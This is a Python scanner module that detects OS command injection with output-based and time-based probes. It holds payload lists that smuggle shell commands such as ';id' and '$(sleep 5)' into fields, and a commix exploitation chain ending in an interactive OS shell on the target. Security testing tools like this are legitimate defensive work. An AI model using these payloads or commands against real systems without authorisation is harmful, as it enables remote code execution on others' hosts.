"""
command_injection — detects OS command injection in URL parameters and form fields.

Two verification techniques (proof, not guesswork):
  1. Output-based — inject a command (id / whoami / dir) and match its output in the response
     (uid=0(root), Volume Serial Number, …).
  2. Time-based — inject a sleep/timeout/ping and confirm the response delay SCALES with the
     requested time (5s clearly longer than 2s), ruling out a slow endpoint.

A confirmed hit is CRITICAL (remote code execution). Skipped in safe mode. A ready commix
command is attached for exploitation on authorised targets.
"""
from __future__ import annotations

import re
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed

from scanner.engine import Finding, ScanEngine, Severity
from scanner.vulns._common import Injector, evidence, is_safe_mode, iter_injectors, timed_get

MODULE = "command_injection"
_TIME_LONG, _TIME_SHORT, _TIME_MAX = 5, 2, 8

_OUTPUT_PAYLOADS = [
    ";id", "|id", "||id", "&&id", "\nid", "$(id)", "`id`",
    "; whoami", "| whoami", "& whoami",
    "& ipconfig", "| dir", "& dir",
]

_OUTPUT_RE = re.compile(
    r"uid=\d+\([a-z0-9_]+\)|gid=\d+\(|Volume Serial Number|Directory of |Windows IP Configuration",
    re.IGNORECASE)

_TIME_PAYLOADS = [
    "; sleep {t}", "| sleep {t}", "|| sleep {t}", "$(sleep {t})", "`sleep {t}`",
    "& timeout /t {t}", "| ping -n {t} 127.0.0.1",
]


def _exploitation_steps(inj: Injector, payload: str) -> list[dict]:
    """The commix kill chain to weaponise a confirmed OS command injection. Authorised targets only."""
    target = (inj.proof(payload) if inj.proof else None) or inj.url or "<injectable request>"
    return [
        {"step": 1, "description": "Confirm the RCE and auto-detect the injection technique.",
         "command": f'commix -u "{target}" --batch'},
        {"step": 2, "description": "Run a single OS command as proof of execution.",
         "command": f'commix -u "{target}" --batch --os-cmd="id"'},
        {"step": 3, "description": "Drop into an interactive pseudo-shell on the host.",
         "command": f'commix -u "{target}" --batch --os-shell'},
    ]


def _finding(inj: Injector, payload: str, technique: str, signal: str,
             proof_lines: list[str] | None = None) -> Finding:
    proof_url = inj.proof(payload) if inj.proof else None
    commix = f'commix -u "{proof_url}"' if proof_url else None
    return Finding(
        module=MODULE,
        title=f"OS Command Injection ({technique}): {inj.title}",
        description=(f"Input to {inj.label} is passed to an OS shell and executed, confirmed by "
                     f"{technique} verification with the payload {payload!r}."
                     + (f" Output signal observed: {signal!r}." if signal else "")
                     + " Impact: this is remote code execution — an attacker can run arbitrary commands "
                     "as the web/application user, read or modify files, harvest credentials and pivot "
                     "into the internal network."
                     + (f"\n\nExploit with commix (authorised targets only):\n  {commix}" if commix else "")),
        severity=Severity.CRITICAL,
        recommendation=("Never build a shell command from user input. Call the OS API with an argument "
                        "array and no shell (e.g. subprocess with shell=False, execve) so input is data, "
                        "not code; avoid system()/popen()/backticks. Where a command is unavoidable, "
                        "validate against a strict allowlist of known-good values and run with least "
                        "privilege. Stripping metacharacters alone is not sufficient."),
        raw={"location": inj.label, "parameter": inj.param, "technique": technique,
             "payload": payload, "proof_url": proof_url, "commix": commix, "confidence": "high",
             "verified": True,
             "verification": ("command output returned in the response"
                              if technique == "output-based"
                              else "injected sleep delayed the response proportionally"),
             "evidence": proof_lines or [f"injected into {inj.label}: {payload}"],
             "exploitation": _exploitation_steps(inj, payload)},
    )


def _test(engine: ScanEngine, inj: Injector, allow_time: bool) -> Finding | None:
    # 1. Output-based — the command output must be INTRODUCED by our payload, not already present in
    #    the clean response. A page that legitimately contains "Directory of ", "uid=0(root)" or
    #    "Windows IP Configuration" (a Linux/Windows tutorial, a real directory listing) would otherwise
    #    false-positive. Inject a harmless sentinel value first and only trust the signal if it is absent
    #    from that baseline.
    base = inj.inject(f"hades{uuid.uuid4().hex[:8]}")
    base_has_signal = base is not None and _OUTPUT_RE.search(base.text) is not None
    if not base_has_signal:
        for payload in _OUTPUT_PAYLOADS:
            resp = inj.inject(payload)
            if resp is not None and (m := _OUTPUT_RE.search(resp.text)):
                return _finding(inj, payload, "output-based", m.group(0),
                                evidence(inj, payload, resp,
                                         indicator=f"command output appeared in response "
                                                   f"(absent in baseline): {m.group(0)}"))

    # 2. Time-based (URL parameters only — needs a timeable proof URL)
    if allow_time and inj.proof:
        base_t = timed_get(engine, inj.proof("1"))
        if base_t is not None:
            for tmpl in _TIME_PAYLOADS:
                long_t = timed_get(engine, inj.proof(tmpl.format(t=_TIME_LONG)))
                if long_t is None or (long_t - base_t) < _TIME_LONG - 1.5:
                    continue
                short_t = timed_get(engine, inj.proof(tmpl.format(t=_TIME_SHORT)))
                if short_t is not None and (long_t - short_t) >= (_TIME_LONG - _TIME_SHORT) - 1.5:
                    # Re-confirm the long delay so a one-off network spike can't fake a hit.
                    confirm_t = timed_get(engine, inj.proof(tmpl.format(t=_TIME_LONG)))
                    if confirm_t is None or (confirm_t - base_t) < _TIME_LONG - 1.5:
                        continue  # delay didn't reproduce → jitter, not an injected sleep
                    long_payload = tmpl.format(t=_TIME_LONG)
                    return _finding(
                        inj, long_payload, "time-based", "",
                        [f"injected into {inj.label}: {long_payload}",
                         f"matched: response delay scales and reproduced — {long_t:.1f}s/{confirm_t:.1f}s "
                         f"(t={_TIME_LONG}) vs {short_t:.1f}s (t={_TIME_SHORT}) vs {base_t:.1f}s baseline"])
    return None


def run(engine: ScanEngine) -> list[Finding]:
    if is_safe_mode(engine):
        return [Finding(MODULE, "Command Injection Scan Skipped (Safe Mode)",
                        "Active command-injection probing was skipped because safe mode is enabled.",
                        Severity.INFO, "Re-run without safe mode on an authorised target.",
                        {"reason": "safe_mode", "confidence": "high"})]

    injectors = iter_injectors(engine)
    if not injectors:
        return [Finding(MODULE, "Command Injection: No Injectable Inputs Found",
                        "No URL parameters or form fields were discovered to test.",
                        Severity.INFO, "", {"confidence": "high"})]

    findings: list[Finding] = []
    with ThreadPoolExecutor(max_workers=engine.threads) as pool:
        futures = {pool.submit(_test, engine, inj, i < _TIME_MAX): inj
                   for i, inj in enumerate(injectors)}
        for future in as_completed(futures):
            result = future.result()
            if result:
                findings.append(result)

    if not findings:
        return [Finding(MODULE, "Command Injection: None Detected",
                        f"Tested {len(injectors)} input(s) with output- and time-based techniques.",
                        Severity.INFO, "", {"inputs_tested": len(injectors), "confidence": "high"})]
    return findings
